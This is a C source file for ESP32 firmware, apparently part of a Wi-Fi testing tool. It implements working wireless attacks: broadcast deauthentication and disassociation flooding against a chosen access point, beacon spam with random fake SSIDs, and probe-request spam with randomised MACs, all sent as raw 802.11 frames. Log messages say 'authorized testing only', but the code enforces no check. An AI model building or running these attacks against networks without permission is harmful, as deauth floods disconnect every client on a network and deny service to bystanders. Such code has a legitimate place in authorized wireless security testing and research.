#include <string.h>
#include "active.h"
#include "wifi_mgr.h"
#include "esp_wifi.h"
#include "esp_random.h"
#include "app_log.h"

static const char *TAG = "active";
static volatile bool s_run = false;
static TaskHandle_t s_task;

static active_cfg_t s_cfg;

static void build_deauth(uint8_t *f, size_t *len, const uint8_t bssid[6], const uint8_t dst[6], uint16_t reason, bool disassoc)
{
    memset(f, 0, 26);
    // Frame control: subtype deauth (0xc) or disassoc (0xa), type mgmt
    f[0] = disassoc ? 0xa0 : 0xc0;
    f[1] = 0x00;
    // duration
    // addr1 = dst, addr2 = bssid, addr3 = bssid
    memcpy(f+4, dst, 6); memcpy(f+10, bssid, 6); memcpy(f+16, bssid, 6);
    // reason code
    f[24] = reason & 0xff; f[25] = (reason >> 8) & 0xff;
    *len = 26;
}

static void send_frame(const uint8_t *f, size_t len)
{
    // esp_wifi_80211_tx requires STA/AP started; works in STA mode
    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, f, len, false);
    if (err != ESP_OK) ESP_LOGD(TAG, "tx err=%s", esp_err_to_name(err));
}

static void random_mac(uint8_t mac[6]) { esp_fill_random(mac, 6); mac[0] = (mac[0] | 0x02) & 0xfe; }

static void build_beacon(uint8_t *f, size_t *len, const char *ssid, uint8_t ch)
{
    uint8_t mac[6]; random_mac(mac);
    memset(f, 0, 128);
    f[0]=0x80; f[1]=0x00; // beacon
    memset(f+4, 0xff, 6); // dst broadcast
    memcpy(f+10, mac, 6); // src
    memcpy(f+16, mac, 6); // bssid
    // fixed params: timestamp(8) interval(2) capabilities(2)
    f[32]=0x64; f[33]=0x00; // interval 100
    f[34]=0x11; f[35]=0x04; // capabilities
    uint8_t *p = f+36;
    uint8_t ssid_len = strlen(ssid); if (ssid_len>32) ssid_len=32;
    *p++=0; *p++=ssid_len; memcpy(p, ssid, ssid_len); p+=ssid_len; // SSID
    uint8_t rates[] = {0x82,0x84,0x8b,0x96}; *p++=1; *p++=sizeof(rates); memcpy(p,rates,sizeof(rates)); p+=sizeof(rates);
    *p++=3; *p++=1; *p++=ch; // DS param
    *len = p - f;
}

static void build_probe_req(uint8_t *f, size_t *len, const char *ssid)
{
    uint8_t mac[6]; random_mac(mac);
    memset(f, 0, 96);
    f[0]=0x40; f[1]=0x00; // probe req
    memset(f+4, 0xff, 6);
    memcpy(f+10, mac, 6);
    memset(f+16, 0xff, 6);
    uint8_t *p = f+24;
    uint8_t ssid_len = strlen(ssid); if (ssid_len>32) ssid_len=32;
    *p++=0; *p++=ssid_len; memcpy(p, ssid, ssid_len); p+=ssid_len;
    uint8_t rates[] = {0x82,0x84,0x8b,0x96}; *p++=1; *p++=sizeof(rates); memcpy(p,rates,sizeof(rates)); p+=sizeof(rates);
    *len = p - f;
}

static void active_task(void *arg)
{
    active_cfg_t cfg = s_cfg;
    wifi_mgr_set_channel(cfg.channel);
    const uint8_t bcast[6] = {0xff,0xff,0xff,0xff,0xff,0xff};
    TickType_t start = xTaskGetTickCount();
    uint32_t sent = 0;
    const char *mname = (cfg.mode==ACT_DEAUTH)?"deauth":(cfg.mode==ACT_DISASSOC)?"disassoc":(cfg.mode==ACT_BEACON_SPAM)?"beacon":"probe";
    char bs[18]="-"; if(cfg.has_bssid) bssid_to_str(cfg.bssid,bs,sizeof(bs));
    app_log("active: start mode=%s ch=%u target=%s dur=%ds ssid='%s' rand=%d (authorized only)", mname, cfg.channel, bs, cfg.duration_sec, cfg.ssid, cfg.random_ssid);
    ESP_LOGW(TAG, "ACTIVE start mode=%d ch=%u duration=%ds (authorized testing only)", cfg.mode, cfg.channel, cfg.duration_sec);

    while (s_run) {
        if (cfg.duration_sec > 0 && (xTaskGetTickCount() - start) > pdMS_TO_TICKS(cfg.duration_sec*1000)) break;
        if (cfg.mode == ACT_DEAUTH || cfg.mode == ACT_DISASSOC) {
            if (!cfg.has_bssid) { ESP_LOGE(TAG, "BSSID required"); break; }
            uint8_t frame[26]; size_t flen;
            build_deauth(frame, &flen, cfg.bssid, bcast, 7, cfg.mode == ACT_DISASSOC);
            for (int i=0;i<10 && s_run;i++) { send_frame(frame, flen); sent++; vTaskDelay(pdMS_TO_TICKS(10)); }
            vTaskDelay(pdMS_TO_TICKS(100));
        } else if (cfg.mode == ACT_BEACON_SPAM) {
            char ssid[33];
            if (cfg.ssid[0] && !cfg.random_ssid) {
                strncpy(ssid, cfg.ssid, sizeof(ssid)-1); ssid[sizeof(ssid)-1]=0;
            } else if (cfg.ssid[0] && cfg.random_ssid) {
                snprintf(ssid, sizeof(ssid), "%.*s-%04x", 26, cfg.ssid, (unsigned)(esp_random() & 0xffff));
            } else {
                snprintf(ssid, sizeof(ssid), "ghost-%04x", (unsigned)(esp_random() & 0xffff));
            }
            uint8_t frame[128]; size_t flen; build_beacon(frame, &flen, ssid, cfg.channel);
            send_frame(frame, flen); sent++;
            vTaskDelay(pdMS_TO_TICKS(50));
        } else if (cfg.mode == ACT_PROBE_SPAM) {
            char ssid[33];
            if (cfg.ssid[0] && !cfg.random_ssid) {
                strncpy(ssid, cfg.ssid, sizeof(ssid)-1); ssid[sizeof(ssid)-1]=0;
            } else if (cfg.ssid[0] && cfg.random_ssid) {
                snprintf(ssid, sizeof(ssid), "%.*s-%04x", 26, cfg.ssid, (unsigned)(esp_random() & 0xffff));
            } else {
                snprintf(ssid, sizeof(ssid), "probe-%04x", (unsigned)(esp_random() & 0xffff));
            }
            uint8_t frame[96]; size_t flen; build_probe_req(frame, &flen, ssid);
            send_frame(frame, flen); sent++;
            vTaskDelay(pdMS_TO_TICKS(30));
        } else break;
    }

    app_log("active: stop sent=%u", (unsigned)sent);
    ESP_LOGW(TAG, "ACTIVE stop sent=%u", (unsigned)sent);
    s_run = false;
    app_state_get()->active = false;
    if (app_state_get()->mode == MODE_ACTIVE) app_state_get()->mode = MODE_IDLE;
    vTaskDelete(NULL);
}

esp_err_t active_start_cfg(const active_cfg_t *cfg)
{
    if (s_run) return ESP_ERR_INVALID_STATE;
    s_cfg = *cfg;
    s_run = true;
    app_state_get()->active = true;
    app_state_get()->mode = MODE_ACTIVE;
    return xTaskCreate(active_task, "active", 4096, NULL, 5, &s_task) == pdPASS ? ESP_OK : ESP_FAIL;
}

esp_err_t active_start(active_mode_t mode, const uint8_t bssid[6], uint8_t channel, int duration_sec)
{
    active_cfg_t cfg = {0};
    cfg.mode = mode;
    cfg.channel = channel;
    cfg.duration_sec = duration_sec;
    cfg.random_ssid = true;
    if (bssid) { memcpy(cfg.bssid, bssid, 6); cfg.has_bssid = true; }
    return active_start_cfg(&cfg);
}

esp_err_t active_stop(void)
{
    s_run = false;
    return ESP_OK;
}
